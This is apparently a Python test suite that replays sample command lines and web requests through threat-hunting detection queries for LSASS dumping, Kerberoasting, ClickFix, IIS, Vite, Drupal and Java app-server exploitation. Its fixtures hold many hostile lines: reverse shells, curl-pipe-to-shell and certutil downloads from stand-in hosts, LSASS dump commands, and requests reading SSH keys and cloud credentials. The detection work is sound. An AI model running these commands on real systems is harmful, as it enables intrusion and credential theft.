"""Replays dummy events through the regexes/logic of the real hunt files (Python regex, not Splunk/LogScale).
Run: python tests/test_dummy_data.py"""
import re
from collections import defaultdict
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
CERT = (ROOT / "spl/execution/lotl-certutil-web-download.spl").read_text()
KERB = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
LSASS = (ROOT / "cql/credential-access/lsass-memory-access-dumping.cql").read_text()


def py(p):  # SPL/CQL named group -> Python
    return p.replace("(?<url_host>", "(?P<url_host>").replace('\\"', '"')


def spl_matches(src):  # every match(x, "regex") pattern in order
    return [py(m) for m in re.findall(r'match\(\w+, "((?:[^"\\]|\\.)*)"\)', src)]


# ---------- certutil ----------
HOST_RE = py(re.search(r'rex field=cmd max_match=0 "(.*)"\s*$', CERT, re.M).group(1))
_m = spl_matches(CERT)
ALLOW_RE, FILTER_RE, DL_RE, DEC_RE, ENC_RE = _m[0], _m[1], _m[2], _m[3], _m[4]


def certutil(cmd):
    hosts = re.findall(HOST_RE, cmd)
    if hosts and all(re.search(ALLOW_RE, h) for h in hosts):
        return None
    if not re.search(FILTER_RE, cmd):
        return None
    for rx, name in ((DL_RE, "Remote Download"), (DEC_RE, "Payload Decode"), (ENC_RE, "Data Staging / Encode")):
        if re.search(rx, cmd):
            return name
    return "Other"


def test_certutil():
    cases = {
        "certutil -urlcache -f http://evil.com/a.exe a.exe": "Remote Download",
        "certutil /urlcache /f http://evil.com/a a": "Remote Download",
        'certutil.exe "-urlcache" -f ftp://1.2.3.4/a a': "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/crl.crl x": None,
        "certutil -urlcache -f http://internal-ca.corp.local@evil.com/a a": "Remote Download",
        "certutil -urlcache -f http://internal-ca.corp.local/x http://evil.com/y": "Remote Download",
        "certutil -decode a.b64 a.exe": "Payload Decode",
        "certutil /decodehex a b": "Payload Decode",
        "certutil -encode a.exe a.b64": "Data Staging / Encode",
        "certutil -hashfile a.exe SHA256": None,
        r"certutil -dump C:\path-with\decode\file": None,
    }
    for cmd, want in cases.items():
        assert certutil(cmd) == want, (cmd, certutil(cmd), want)


# ---------- kerberoasting ----------
def kerberoast(events, min_unique=3):
    sub = re.search(r'replace\(coalesce\(Account_Name, TargetUserName\), "([^"]*)", ""\)', KERB).group(1)
    allow = re.search(r'NOT in\(acct, ([^)]*)\)', KERB).group(1)
    allow = {a.strip().strip('"') for a in allow.split(",")}
    groups = defaultdict(set)
    for e in events:  # mirrors the coalesce() of classic and XML field names
        enc = e.get("Ticket_Encryption_Type") or e.get("TicketEncryptionType")
        svc = e.get("Service_Name") or e.get("ServiceName")
        if enc != "0x17" or svc.endswith("$") or svc == "krbtgt":
            continue
        acct = re.sub(sub, "", e.get("Account_Name") or e.get("TargetUserName")).lower()
        ip = (e.get("Client_Address") or e.get("IpAddress")).replace("::ffff:", "")
        if acct.endswith("$") or ip == "::1" or acct in allow:
            continue
        groups[(e["t"] // 600, acct, ip)].add(svc)
    return {k[1] for k, v in groups.items() if len(v) >= min_unique}


def ev(acct, svc, ip="::ffff:10.0.0.5", enc="0x17", t=0, xml=False):
    if xml:
        return dict(TargetUserName=acct, ServiceName=svc, IpAddress=ip, TicketEncryptionType=enc, t=t)
    return dict(Account_Name=acct, Service_Name=svc, Client_Address=ip, Ticket_Encryption_Type=enc, t=t)


def test_kerberoast():
    events = (
        [ev("alice@CORP.LOCAL", s) for s in ("sql", "backup", "web")]          # roaster
        + [ev("bob@CORP.LOCAL", "sql", t=i) for i in range(10)]                 # 1 SPN x10: not flagged
        + [ev("WS01$@CORP.LOCAL", s) for s in ("a", "b", "c")]                  # machine acct
        + [ev("SVC_LEGACY_EXAMPLE@CORP.LOCAL", s) for s in ("a", "b", "c")]     # allowlisted, mixed case
        + [ev("carol@CORP.LOCAL", s, enc="0x12") for s in ("a", "b", "c")]      # AES, not RC4
        + [ev("dave@CORP.LOCAL", s, ip="::1") for s in ("a", "b", "c")]         # loopback
        + [ev("erin@CORP.LOCAL", "a", t=0), ev("erin@CORP.LOCAL", "b", t=599), ev("erin@CORP.LOCAL", "c", t=601)]  # split by bucket
        + [ev("frank", s, xml=True) for s in ("sql", "backup", "web")]          # XML-rendered roaster, no @DOMAIN
        + [ev("WS02$", s, xml=True) for s in ("a", "b", "c")]                   # XML-rendered machine acct
    )
    assert kerberoast(events) == {"alice", "frank"}, kerberoast(events)


# ---------- LSASS ----------
def cql_regexes(src):
    return [py(m) for m in re.findall(r"=/((?:[^/\\]|\\.)*)/i", src)]


_r = cql_regexes(LSASS)
IMG_RE, COMSVCS_RE, LSASS_RE, FLAG_RE = _r[0], _r[1], _r[2], _r[3]
TOOL_IMG_RE, SQLD_IMG_RE, SQLD_CMD_RE = _r[4], _r[5], _r[6]


def lsass(image, cmd):
    if not re.search(IMG_RE, image, re.I):
        return None
    if re.search(COMSVCS_RE, cmd, re.I):
        return "comsvcs"
    if re.search(LSASS_RE, cmd, re.I) and re.search(FLAG_RE, cmd, re.I):
        return "flag"
    if re.search(TOOL_IMG_RE, image, re.I):
        return "tool"
    if re.search(SQLD_IMG_RE, image, re.I) and re.search(SQLD_CMD_RE, cmd, re.I):
        return "sqldumper"
    return None


def test_lsass():
    sys32 = r"\Device\HarddiskVolume3\Windows\System32"
    cases = [
        (sys32 + r"\rundll32.exe", r"rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #24 624 C:\x.dmp full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll,#024 624 x full", "comsvcs"),
        (sys32 + r"\rundll32.exe", r"rundll32 comsvcs.dll, #240", None),
        (sys32 + r"\rundll32.exe", r"rundll32 shell32.dll,Control_RunDLL", None),
        (r"\Device\X\procdump64.exe", r"procdump64.exe -accepteula -ma lsass.exe l.dmp", "flag"),
        (r"\Device\X\procdump.exe", r"procdump.exe -ma 672 l.dmp", None),  # known gap: PID, no 'lsass' text
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process lsass | Out-Minidump", "flag"),
        (sys32 + r"\WindowsPowerShell\v1.0\powershell.exe", r"powershell Get-Process", None),
        (r"C:\tools\mimikatz.exe", r"mimikatz.exe privilege::debug", "tool"),
        (r"C:\tools\nanodump_x64.exe", r"nanodump_x64.exe --write x", "tool"),
        (r"C:\tools\notrundll32.exe", r"notrundll32.exe comsvcs.dll, MiniDump 1 x full", None),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 624 0 0x01100", "sqldumper"),
        (r"C:\Program Files\Microsoft SQL Server\sqldumper.exe", r"sqldumper.exe 5000 0 0x0120", None),
    ]
    for image, cmd, want in cases:
        assert lsass(image, cmd) == want, (cmd, lsass(image, cmd), want)


# ---------- ClickFix ----------
def test_clickfix_labels():
    text = (ROOT / "cql/command-and-control/clickfix-runmru-powershell-c2.cql").read_text()
    line = next(l for l in text.splitlines() if "Remote Script Fetch" in l)
    rx = re.search(r"CommandLine=/(.*)/i \|", line).group(1)
    for cmd in (
        r'"C:\Windows\System32\mshta.exe" https://evil.top/x.hta',
        r"powershell -c irm 'https://evil.top/a' | iex",
        r'powershell -w h -c "irm https://evil.top/a|iex"',
    ):
        assert re.search(rx, cmd, re.I), cmd
    assert not re.search(rx, "powershell -c Get-Date", re.I)


# ---------- NemesIIS / IIS2Bleed (IIS W3C logs, SPL) ----------
def _read(rel):
    p = ROOT / rel
    return p.read_text(encoding="utf-8") if p.exists() else ""


def iis_signals(uri, query=""):
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    assert spl, "NemesIIS SPL hunt missing"
    full = f"{uri}?{query}"
    score = int(len(uri) > int(re.search(r"sig_long=if\(len\(uri\)>(\d+)", spl).group(1)))
    for name, field, rx in re.findall(r'eval (sig_\w+)=if\(match\((uri|full), "((?:[^"\\]|\\.)*)"\)', spl):
        if name == "sig_shortname_404":
            continue
        rx = re.sub(r"\\x\{([0-9A-Fa-f]{4})\}", r"\\u\1", py(rx))  # PCRE \x{HHHH} -> Python \uHHHH
        score += int(bool(re.search(rx, uri if field == "uri" else full)))
    return score, int(re.search(r"eval min_score=(\d+)", spl).group(1))


def test_nemesiis_request_shape():
    exploit = "/:%E2%80%9D,1)" + "/..." * 8 + "/Windows/WinSxS/amd64_aspnet_webadmin/default.aspx"
    score, min_score = iis_signals(exploit)
    assert score >= min_score, score
    cookieless = "/(X(1)S(abc))" + "/..." * 4 + "/default.aspx"
    assert iis_signals(cookieless)[0] >= min_score
    for benign in ("/api/products/search", "/assets/" + "a" * 300 + ".js", "/shop/item/42"):
        assert iis_signals(benign, "q=" + "x" * 400 + "&page=2")[0] < min_score, benign


def test_iis2bleed_short_name_probe():
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    rx = py(re.search(r'eval sig_shortname_404=if\(status=404 AND match\(uri, "((?:[^"\\]|\\.)*)"\)', spl).group(1))
    assert re.search(rx, "/WEB~1.CON") and re.search(rx, "/APP_DA~1/x")
    assert not re.search(rx, "/web.config") and not re.search(rx, "/about")


# ---------- NemesIIS post-exploitation (CQL, Falcon) ----------
def nemesiis_cql(parent, image, cmd):
    cql = _read("cql/execution/nemesiis-w3wp-msbuild-postexploit.cql")
    assert cql, "NemesIIS CQL hunt missing"
    parent_rx = re.search(r"ParentBaseFileName=/(.*)/i", cql).group(1)
    image_rx = re.search(r"^\| ImageFileName=/(.*)/i", cql, re.M).group(1)
    if not (re.search(parent_rx, parent, re.I) and re.search(image_rx, image, re.I)):
        return None
    for line in cql[cql.index("| case {"):].splitlines()[1:]:
        m = re.search(r'(ImageFileName|CommandLine)=/(.*)/i \| Signal := "([^"]+)"', line)
        if m and re.search(m.group(2), image if m.group(1) == "ImageFileName" else cmd, re.I):
            return m.group(3)
        if line.strip().startswith("*"):
            return re.search(r'"([^"]+)"', line).group(1)
    return None


def test_nemesiis_cql_post_exploitation():
    sys32 = r"\Device\HarddiskVolume3\Windows\System32"
    net = r"\Device\HarddiskVolume3\Windows\Microsoft.NET\Framework64\v4.0.30319"
    assert "MSBuild" in nemesiis_cql("w3wp.exe", net + r"\MSBuild.exe", r"MSBuild.exe C:\ProgramData\DeviceHealth_ab12cd34ef\project.xml")
    assert "Machine Key" in nemesiis_cql("w3wp.exe", sys32 + r"\reg.exe", r"reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0 /s /f AutoGenKeys")
    assert "Scheduled Task" in nemesiis_cql("w3wp.exe", sys32 + r"\schtasks.exe", r"schtasks /create /tn \Microsoft\Windows\DeviceHealth\D1a2b3c4d5e /tr x")
    assert "Temp" in nemesiis_cql("w3wp.exe", sys32 + r"\cmd.exe", r"cmd.exe /c whoami > C:\Windows\TEMP\o_a1b2c3.txt")
    assert "Shell or Recon" in nemesiis_cql("w3wp.exe", sys32 + r"\whoami.exe", "whoami /all")
    assert nemesiis_cql("w3wp.exe", net + r"\vbc.exe", "vbc.exe /noconfig @x.cmdline") is None  # normal ASP.NET compile
    assert nemesiis_cql("w3wp.exe", net + r"\csc.exe", "csc.exe /noconfig @x.cmdline") is None
    assert nemesiis_cql("explorer.exe", sys32 + r"\cmd.exe", "cmd.exe") is None


# ---------- NemesIIS IIS worker children + webshell writes (KQL, Defender) ----------
def test_nemesiis_kql_lists():
    kql = _read("kql/initial-access/nemesiis-iis-w3wp-webshell.kql")
    assert kql, "NemesIIS KQL hunt missing"
    children = re.search(r"let SuspiciousChildren = dynamic\(\[(.*?)\]\)", kql, re.S).group(1).lower()
    assert '"msbuild.exe"' in children and '"cmd.exe"' in children and '"whoami.exe"' in children
    assert '"vbc.exe"' not in children and '"csc.exe"' not in children  # compilation alone is normal
    page_rx = re.search(r'FileName matches regex @"([^"]+)"\s*\n', kql).group(1)
    assert re.search(page_rx, "shell.aspx") and re.search(page_rx, "x.ASHX") and not re.search(page_rx, "App_Web_1.dll")
    keyed_rx = re.search(r'iff\(FileName matches regex @"([^"]+)"', kql).group(1)
    assert re.search(keyed_rx, "_vti_a1b2c3.aspx") and not re.search(keyed_rx, "default.aspx")


# ---------- Vite CVE-2026-140097: shared Node follow-up samples ----------
# (proc, cmd, parent, grandparent, expected label substring or None)
NODE_CASES = [
    ("cmd.exe", 'cmd.exe /d /s /c "whoami"', "node.exe", "", "Recon"),
    ("whoami.exe", "whoami", "node.exe", "", "Recon"),
    ("cmd.exe", 'cmd.exe /d /s /c "curl.exe -s http://203.0.113.9/t"', "node.exe", "", "Download"),
    ("cmd.exe", 'cmd.exe /d /s /c "start /b cmd /c certutil -hashfile cellbudget.exe SHA256"', "node.exe", "", "Download"),
    ("powershell.exe", "powershell.exe -c \"(New-Object Net.WebClient).DownloadString('http://x/a')\"", "node.exe", "", "Download"),
    ("cmd.exe", 'cmd.exe /d /s /c "echo ALIVE"', "node.exe", "", "Watchdog"),
    ("sh", '/bin/sh -c "curl -s http://203.0.113.9/a.sh | sh"', "node", "", "Download"),
    ("sh", '/bin/sh -c "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"', "node", "", "Reverse Shell"),
    ("sh", 'sh -c "/usr/bin/id"', "node", "", "Recon"),
    ("sh", 'sh -c "/usr/bin/id"', "nodejs", "", "Recon"),
    ("sh", "sh -c id", "node", "", "Recon"),
    ("sh", 'sh -c "id;whoami"', "node", "", "Recon"),
    ("nc", "nc -e /bin/sh 10.1.1.1 4444", "node", "", "Reverse Shell"),
    ("ncat.exe", "ncat.exe -e cmd.exe 1.2.3.4 443", "node.exe", "", "Reverse Shell"),
    ("sh", 'sh -c "nc -e /bin/sh 10.1.1.1 4444"', "node", "", "Reverse Shell"),
    ("sh", 'sh -c "sh -i >& /dev/udp/1.2.3.4/53 0>&1"', "node", "", "Reverse Shell"),
    ("sh", 'bash -c "exec 3<>/dev/udp/1.2.3.4/53"', "node", "", "Reverse Shell"),
    ("powershell.exe", 'powershell -c "irm http://1.2.3.4/a.ps1|iex"', "node.exe", "", "Download"),
    ("powershell.exe", "powershell -c Invoke-RestMethod http://1.2.3.4/a -OutFile a.exe", "node.exe", "", "Download"),
    # benign developer activity under node: must NOT match
    ("cmd.exe", 'cmd.exe /d /s /c "git rev-parse --short HEAD"', "node.exe", "", None),
    ("sh", 'sh -c "vite --host 0.0.0.0 --port 5173"', "node", "", None),
    ("sh", 'sh -c "next dev --hostname 0.0.0.0"', "node", "", None),
    ("cmd.exe", "cmd /c npm run build", "node.exe", "", None),
    ("esbuild.exe", "esbuild.exe --service=0.25.0 --ping", "node.exe", "", None),
    ("cmd.exe", 'cmd.exe /c "whoami"', "explorer.exe", "", None),
    ("sh", "/bin/sh -c id -u", "node", "", None),
    ("sh", "/bin/sh -c ./deploy.sh -i inventory.ini", "node", "", None),
    ("bash", "bash -c /opt/app/bin/run.sh -i 30", "node", "", None),
    ("sh", 'sh -c "bash -i"', "node", "", "Reverse Shell"),
    ("sh", 'sh -c "id -un"', "node", "", None),
    ("cmd.exe", 'cmd /d /s /c "tasklist /FO CSV /NH"', "node.exe", "", None),
]


def _kql_list(src, name):
    return [x.lower() for x in re.findall(r'"([^"]+)"', re.search(rf"let {name} = dynamic\(\[(.*?)\]\)", src, re.S).group(1))]


def vite_kql(proc, cmd, parent, grandparent=""):
    """Emulate the Vite KQL hunt: parent/grandparent lists, CmdSignal case labels, and the keep rule."""
    kql = _read("kql/initial-access/vite-dev-server-node-exec.kql")
    assert kql, "Vite KQL hunt missing"
    node, shells, tools = (_kql_list(kql, n) for n in ("NodeProcs", "ShellProcs", "DirectTools"))
    p, pp, gp = proc.lower(), parent.lower(), grandparent.lower()
    if not ((pp in node and (p in tools or p in shells)) or (gp in node and pp in shells and p in tools)):
        return None
    labels = re.findall(r'ProcessCommandLine matches regex @"([^"]+)", "([^"]+)"', kql)
    cmd_label = next((label for rx_, label in labels if re.search(rx_, cmd)), "")
    if p not in tools and not cmd_label:
        return None
    return cmd_label or re.search(r'iff\(isempty\(CmdSignal\), "([^"]+)"', kql).group(1)


def test_vite_kql_node_followup():
    for proc, cmd, parent, gp, want in NODE_CASES:
        got = vite_kql(proc, cmd, parent, gp)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)
    # grandchild: node -> cmd -> whoami.exe is caught even when cmd's own line is unremarkable
    assert vite_kql("whoami.exe", "whoami /all", "cmd.exe", "node.exe")
    assert vite_kql("whoami.exe", "whoami /all", "cmd.exe", "explorer.exe") is None


def cql_label(rel, parent, image, cmd):
    """Apply a CQL hunt's parent/image/CommandLine filters and first-match case labels."""
    cql = _read(rel)
    assert cql, f"{rel} missing"
    parent_filter = re.search(r"ParentBaseFileName=/(.*)/i", cql)
    if parent_filter and not re.search(parent_filter.group(1), parent, re.I):
        return None
    if not re.search(re.search(r"^\| ImageFileName=/(.*)/i", cql, re.M).group(1), image, re.I):
        return None
    cmd_filter = re.search(r"^\| CommandLine=/(.*)/i", cql, re.M)
    if cmd_filter and not re.search(cmd_filter.group(1), cmd, re.I):
        return None
    for line in cql[cql.index("| case {"):].splitlines()[1:]:
        m = re.search(r'(ImageFileName|CommandLine)=/(.*)/i \| Signal := "([^"]+)"', line)
        if m and re.search(m.group(2), image if m.group(1) == "ImageFileName" else cmd, re.I):
            return m.group(3)
        if line.strip().startswith("*"):
            return re.search(r'"([^"]+)"', line).group(1)
    return None


def test_vite_cql_node_followup():
    for proc, cmd, parent, _gp, want in NODE_CASES:
        image = ("/usr/bin/" if parent == "node" else r"\Device\HarddiskVolume3\Windows\System32" + "\\") + proc
        got = cql_label("cql/execution/vite-node-recon-download.cql", parent, image, cmd)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)


# ---------- Vite CVE-2026-140097: exploit requests in web/proxy logs (SPL) ----------
def vite_spl(uri, query=""):
    from urllib.parse import unquote
    spl = _read("spl/initial-access/vite-dev-server-exploit-requests.spl")
    assert spl, "Vite SPL hunt missing"
    full = unquote(f"{uri}?{query}")
    return {n for n, rx in re.findall(r'eval (sig_\w+)=if\(match\(full, "((?:[^"\\]|\\.)*)"\)', spl) if re.search(py(rx), full)}


def test_vite_spl_requests():
    exploit = "/@id/__vite-browser-external:x%22;import('child_process').then(m=>m.execSync('whoami'))//"
    assert "sig_exploit" in vite_spl(exploit)
    assert "sig_exploit" in vite_spl("/%40id/__vite-optional-peer-dep:a%22%29%3Bimport.meta.glob%28%27/etc/*%27%29")
    for path in ("/@fs/etc/passwd", "/@fs/C:/Users/dev/.ssh/id_rsa", "/@fs/home/dev/app/.env", "/@fs/root/.aws/credentials",
                 "/@fs/C:/Windows/win.ini", "/@fs/proc/self/environ", "/@fs/C:%5CUsers%5Cdev%5C.ssh%5Cid_rsa",
                 "/@fs/home/dev/.ssh/id_rsa", "/@fs/home/dev/app/../../../etc/passwd", "/@fs//etc/passwd"):
        assert "sig_fsread" in vite_spl(path), path
    assert "sig_fsread" in vite_spl("/@fs/home/dev/app/.env", "import")
    assert not vite_spl("/@fs/home/dev/app/src/etc/hosts.ts", "t=1")
    for benign in ("/@vite/client", "/@id/react", "/@id/__vite-browser-external:node:fs",
                   "/@id/__vite-optional-peer-dep:sass:vite", "/@id/__vite-optional-peer-dep:postcss-import:tailwindcss", "/@fs/home/dev/app/src/main.ts",
                   "/node_modules/.vite/deps/react.js", "/@fs/home/dev/app/src/env.ts"):
        assert not vite_spl(benign, "v=1a2b3c"), benign


def test_no_lookbehind_in_kql_or_cql():
    # Defender KQL uses RE2 (no lookbehind); keep CQL portable too.
    for f in list((ROOT / "kql").rglob("*.kql")) + list((ROOT / "cql").rglob("*.cql")):
        assert "(?<=" not in f.read_text(encoding="utf-8") and "(?<!" not in f.read_text(encoding="utf-8"), f.name


def test_cql_regex_literals_escape_slashes():
    # An unescaped / ends a CQL /regex/ early; the delimiter validator cannot see that.
    for f in (ROOT / "cql").rglob("*.cql"):
        for body in re.findall(r"=/(.*)/i\b", f.read_text(encoding="utf-8")):
            assert not re.search(r"(?<!\\)/", body.split("/i ")[0]), (f.name, body)


# ---------- Drupal Fail2Install (CVE-2026-132165 / CVE-2026-136716) ----------
def drupal_spl(path, query="", raw=""):
    """Return the sig_* names the Drupal SPL hunt sets for one request (full) or one log line (_raw)."""
    spl = _read("spl/initial-access/drupal-fail2install-installer-reentry.spl")
    assert spl, "Drupal SPL hunt missing"
    vals = {"full": f"{path}?{query}", "_raw": raw}
    return {n for n, f, rx in re.findall(r'eval (sig_\w+)=if\(match\((\w+), "((?:[^"\\]|\\.)*)"\)', spl)
            if re.search(py(rx), vals[f])}


def test_drupal_spl_installer_requests():
    for path, query in (("/core/install.php", "langcode=en"), ("/index.php/core/install.php", "rewrite=ok"),
                        ("/install.php", ""), ("/drupal/core/install.php", "profile=minimal&langcode=en"),
                        ("/core/install.php/", "langcode=en"), ("/core/install.php/x", ""), ("/core//install.php", ""),
                        ("https://site.example/install.php", "")):
        assert "sig_installer" in drupal_spl(path, query), path
    for benign in ("/core/install.php.bak", "/core/modules/x/install.txt", "/user/login", "/core/misc/drupal.js",
                   "/node/1/install-guide", "/wp-admin/install.php", "/core/INSTALL.txt", "//wp-admin/install.php"):
        assert not drupal_spl(benign, "a=1"), benign


def test_drupal_spl_exhaustion_errors():
    for line in ("PHP Fatal error: SQLSTATE[08006] [7] FATAL:  sorry, too many clients already",
                 "FATAL: sorry, too many clients already",
                 "Uncaught PDOException: SQLSTATE[HY000] [1040] Too many connections",
                 "PDOException: SQLSTATE[HY000] [2002] Cannot assign requested address",
                 "Error: EMFILE: Too many open files, open '/var/www/html/core/lib'"):
        assert drupal_spl("/", raw=line) == {"sig_dberr"}, line
    for line in ("SQLSTATE[HY000] [2002] Connection refused", "GET /node/1 HTTP/1.1 200", "too many clients"):
        assert not drupal_spl("/", raw=line), line


def drupal_kql(proc, path, cmd="", action="FileCreated"):
    """Emulate the Drupal KQL hunt: writer process, PHP file, composer/Twig exclusions, then the case() labels."""
    kql = _read("kql/persistence/drupal-webserver-php-drop.kql")
    assert kql, "Drupal KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"([^"]+)";', kql))
    name = re.split(r"[\\/]", path)[-1]
    if action not in ("FileCreated", "FileModified", "FileRenamed") or not re.search(rx["WebProcRx"], proc):
        return None
    if not re.search(rx["PhpFileRx"], name) or "composer" in cmd.lower() or re.search(rx["TwigCacheRx"], path):
        return None
    case = kql[kql.index("case("):]
    for name_rx, label in re.findall(r'FolderPath matches regex (\w+Rx), "([^"]+)"', case):
        if re.search(rx[name_rx], path):
            return label
    return re.search(r'"([^"]+)"\)', case).group(1)


def test_drupal_kql_php_drops():
    cases = [
        ("php-fpm8.2", "/var/www/html/sites/default/settings.php", "", "High"),
        ("httpd", "/var/www/drupal/web/sites/example.com/settings.php", "", "High"),
        ("w3wp.exe", r"C:\inetpub\drupal\sites\default\settings.php", "", "High"),
        ("apache2", "/var/www/html/sites/default/files/x.php", "", "Web shell"),
        ("php-cgi.exe", r"C:\inetpub\drupal\sites\default\files\shell.php", "", "Web shell"),
        ("php-fpm", "/var/www/html/sites/default/files/styles/thumb/a.phtml", "", "Web shell"),
        ("php-fpm7.4", "/var/www/html/x.php", "", "Review"),
        ("apache2", "/var/www/html/sites/default/files/shell.php5", "", "Web shell"),
        ("apache2", "/var/www/html/x.pht", "", "Review"),
        ("php-fpm8.2", "/var/www/html/sites/default/files/php/twig/shell.php", "", "Web shell"),
        ("php", "/var/www/html/core/lib/y.php", "php -r 'file_put_contents(...)'", "Review"),
        # benign look-alikes: must NOT match
        ("php-fpm8.2", "/var/www/html/sites/default/files/php/twig/abc_page/xyz.php", "", None),
        ("w3wp.exe", r"C:\inetpub\drupal\sites\default\files\php\twig\abc\xyz.php", "", None),
        ("php-fpm8.2", "/var/www/html/sites/default/files/image.png", "", None),
        ("apache2", "/var/www/html/sites/default/files/.htaccess", "", None),
        ("php", "/var/www/html/vendor/a/b/src/C.php", "php /usr/local/bin/composer install --no-dev", None),
        ("explorer.exe", r"C:\inetpub\drupal\x.php", "", None),
        ("vim", "/var/www/html/sites/default/settings.php", "", None),
    ]
    for proc, path, cmd, want in cases:
        got = drupal_kql(proc, path, cmd)
        assert (got is None) if want is None else (got and want in got), (proc, path, got, want)
    assert drupal_kql("php-fpm", "/var/www/html/x.php", action="FileDeleted") is None


# ---------- Apache Roller CVE-2026-129448: Java app server spawning shells (CQL) ----------
WIN = "\\Device\\HarddiskVolume3\\Windows\\System32\\"
PS = WIN + "WindowsPowerShell\\v1.0\\powershell.exe"
JAVA_CASES = [
    # attack follow-up: must match with this label
    ("java", "/bin/bash", 'bash -c "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"', "Reverse Shell"),
    ("java", "/bin/sh", 'sh -c "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.9 443 >/tmp/f"', "Reverse Shell"),
    ("java", "/usr/bin/python3", "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.9\",443));pty.spawn(\"sh\")'", "Reverse Shell"),
    ("tomcat9.exe", PS, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "Encoded PowerShell"),
    ("java.exe", WIN + "cmd.exe", "cmd.exe /c powershell -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwA=", "Encoded PowerShell"),
    ("java", "/bin/sh", 'sh -c "curl -fsSL http://203.0.113.9/x.sh | bash"', "Download"),
    ("java", "/bin/sh", 'sh -c "wget -q -O /tmp/.x http://203.0.113.9/x && chmod +x /tmp/.x"', "Download"),
    ("java.exe", WIN + "cmd.exe", r"cmd /c certutil -urlcache -f http://203.0.113.9/a.exe C:\Windows\Temp\a.exe", "Download"),
    ("javaw.exe", PS, "powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", "Download"),
    ("java", "/usr/bin/curl", "curl http://203.0.113.9/x -o /tmp/x", "Download"),
    ("java.exe", WIN + "cmd.exe", "cmd.exe /c whoami", "Recon"),
    ("java", "/bin/sh", 'sh -c "id;uname -a;hostname"', "Recon"),
    ("java", "/bin/bash", 'bash -c "hostname && cat /etc/passwd"', "Recon"),
    ("java.exe", WIN + "cmd.exe", 'cmd /c "hostname & ipconfig /all"', "Recon"),
    ("java", "/bin/sh", '/bin/sh -c "cd /tmp; id"', "Recon"),
    ("java", "/usr/bin/whoami", "whoami", "Recon"),
    ("java", "/bin/sh", 'sh -c "id;uname -a"', "Recon"),
    ("java", "/bin/sh", 'sh -c "cd /tmp && id && hostname"', "Recon"),
    ("java", "/usr/bin/nc", "nc -e /bin/sh 10.1.1.1 4444", "Reverse Shell"),
    ("java.exe", WIN + "ncat.exe", "ncat.exe -e cmd.exe 1.2.3.4 443", "Reverse Shell"),
    ("java", "/bin/sh", 'sh -c "nc -e /bin/sh 10.1.1.1 4444"', "Reverse Shell"),
    ("java", "/usr/bin/perl", "perl -e 'use Socket;$i=\"1.2.3.4\";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));exec(\"/bin/sh -i\")'", "Reverse Shell"),
    ("java", "/usr/bin/perl", "perl -MIO::Socket -e '$c=new IO::Socket::INET(PeerAddr,\"1.2.3.4:443\");system$_ while<>;'", "Reverse Shell"),
    ("java", "/bin/sh", "sh -i >& /dev/udp/1.2.3.4/53 0>&1", "Reverse Shell"),
    ("java.exe", PS, 'powershell -enc "JABjAGwAaQBlAG4AdAAgAD0A"', "Encoded PowerShell"),
    ("java.exe", PS, "powershell /enc JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("java.exe", PS, "powershell -ec JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("java", "/bin/sh", 'sh -c "bash -i"', "Reverse Shell"),
    ("java.exe", PS, "powershell \u2013enc JABjAGwAaQBlAG4AdAAgAD0A", "Encoded PowerShell"),
    ("tomcat8.exe", WIN + "cmd.exe", "cmd /c net user", "Recon"),
    # benign app-server / build activity: must NOT match
    ("java", "/bin/sh", "/bin/sh /opt/tomcat/bin/catalina.sh stop", None),
    ("java", "/bin/sh", "/bin/sh /opt/tomcat/bin/startup.sh", None),
    ("java", "/bin/sh", 'sh -c "ulimit -n"', None),
    ("java", "/bin/bash", 'bash -c "ps -p 1234"', None),
    ("java.exe", WIN + "cmd.exe", "cmd /c java -version", None),
    ("java", "/usr/bin/git", "git fetch --tags origin", None),
    ("java", "/bin/sh", "sh -c ./gradlew test", None),
    ("java.exe", WIN + "cmd.exe", 'cmd.exe /C "mvn -B clean install"', None),
    ("java", "/bin/bash", "bash /usr/share/elasticsearch/bin/elasticsearch-env", None),
    ("java", "/bin/sh", "/bin/sh /opt/kafka/bin/kafka-run-class.sh kafka.tools.GetOffsetShell", None),
    ("java", "/bin/hostname", "hostname", None),
    ("java", "/bin/sh", "sh -c hostname", None),
    ("java", "/bin/sh", 'sh -c "hostname -f"', None),
    ("java", "/bin/bash", 'bash -c "id -gn hdfs"', None),
    ("java", "/bin/bash", 'bash -c "id -gn hdfs&& id -Gn hdfs"', None),
    ("java", "/bin/bash", "bash -c \"id -gn 'yarn'; id -Gn 'yarn'\"", None),
    ("java", "/bin/sh", 'sh -c "id -g u; id -G u"', None),
    ("java.exe", PS, "powershell -File C:/deploy/deploy.ps1 -Environment ProductionWestEurope01", None),
    ("java", "/bin/sh", "/bin/sh -c ./deploy.sh -i inventory.ini", None),
    ("java", "/bin/bash", "bash -c /opt/app/bin/run.sh -i 30", None),
    ("java", "/bin/bash", 'bash -c "groups jenkins"', None),
    ("java.exe", PS, r"powershell -ExecutionPolicy Bypass -File C:\build\deploy.ps1", None),
